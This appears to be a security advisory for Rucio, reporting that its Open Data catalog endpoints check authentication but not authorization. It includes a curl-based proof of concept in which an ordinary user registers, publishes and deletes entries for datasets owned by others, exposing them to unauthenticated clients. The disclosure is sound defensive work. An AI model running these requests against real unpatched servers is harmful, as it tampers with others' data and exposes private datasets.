---
title: Open Data catalog endpoints perform no authorization
summary: Any logged-in Rucio user can add, change, publish or delete Open Data catalog entries for anyone's datasets, and publishing one shows it to people with no account at all.
ghsa: GHSA-pwxw-f553-2v86
repo: rucio/rucio
severity: medium
cvss: CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:N/I:H/A:N
score: 6.5
cwes: [CWE-862]
ecosystem: pypi
packages:
  - { name: rucio, affected: '>= 38.0.0', patched: '41.5.0, 38.6.3' }
fixes:
  - https://github.com/rucio/rucio/commit/4730cdd22fdd5dcdf922f8ac0b9b3f63f300fe02
  - https://github.com/rucio/rucio/commit/4b6388393765c9af68b01fe53038c3c77cc8c157
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: bziemons, role: coordinator }
  - { login: lgiommi, role: remediation_developer }
  - { login: bari12, role: remediation_reviewer }
  - { login: labkode, role: coordinator }
timeline:
  - { date: 2026-10-07, event: reported }
  - { date: 2026-10-14, event: triaged }
  - { date: 2026-10-15, event: patched }
  - { date: 2026-10-16, event: released, note: 41.5.0 and 38.6.3 }
  - { date: 2026-10-16, event: published }
links:
  - { label: 41.5.0 release notes, url: 'https://github.com/rucio/rucio/releases/tag/41.5.0' }
  - { label: 38.6.3 release notes, url: 'https://github.com/rucio/rucio/releases/tag/38.6.3' }
---

## Summary

The Open Data REST endpoints on `/opendata/dids/<scope>/<name>` (POST, PUT, DELETE) authenticate the caller but never authorize them. Any account with a valid token can register, modify, publish, or delete Open Data catalog entries for any DID in any scope, including DIDs owned by other accounts. Every other write endpoint in Rucio resolves `issuer` and calls `has_permission(...)` before the database write; this path does neither, so there is no owner, admin, or scope check at all.

## Proof of concept

Reproduced against `rucio==41.4.0` installed from PyPI, served through the project's own Flask REST application, with an ordinary (non-admin) `USER` account `poctest` and a dataset `det:dataset1` owned by a different account.

```sh
# poctest is a normal user: a routine admin action is correctly refused
curl -X POST  -H "X-Rucio-Auth-Token: $TOK" .../accounts/foo      # 401 AccessDenied

# but the same token drives the whole Open Data catalog for a DID it does not own
curl -X POST  -H "X-Rucio-Auth-Token: $TOK" .../opendata/dids/det/dataset1   # 201 registered
curl -X PUT   -H "X-Rucio-Auth-Token: $TOK" \
     -d '{"state":"PUBLIC"}'              .../opendata/dids/det/dataset1   # 200 published
curl -X DELETE -H "X-Rucio-Auth-Token: $TOK" .../opendata/dids/det/dataset2 # 204 deleted (DRAFT)

# the published DID is then served to an unauthenticated client
curl .../opendata/public/dids/det/dataset1   # 200 {"scope":"det","name":"dataset1","state":"PUBLIC",...}
```

`OpenDataDIDsView.post/put/delete` (`lib/rucio/web/rest/flaskapi/v1/opendata.py`) call `gateway.opendata.add_opendata_did` / `update_opendata_did` / `delete_opendata_did`, none of which take an `issuer` or reach the permission layer. The handlers' `except AccessDenied` branches are never triggered, because nothing below them raises it.

## Impact

An authenticated low-privilege user can tamper with or delete the global Open Data catalog for arbitrary DIDs, and flip other accounts' closed datasets to PUBLIC, which exposes them (name, scope, metadata, DOI, and, where `opendata.rule_enable` is set, file lists and download URLs) to unauthenticated clients via `/opendata/public/`. Publishing can also create a replication rule under the configured `opendata.rule_account` (default `root`).
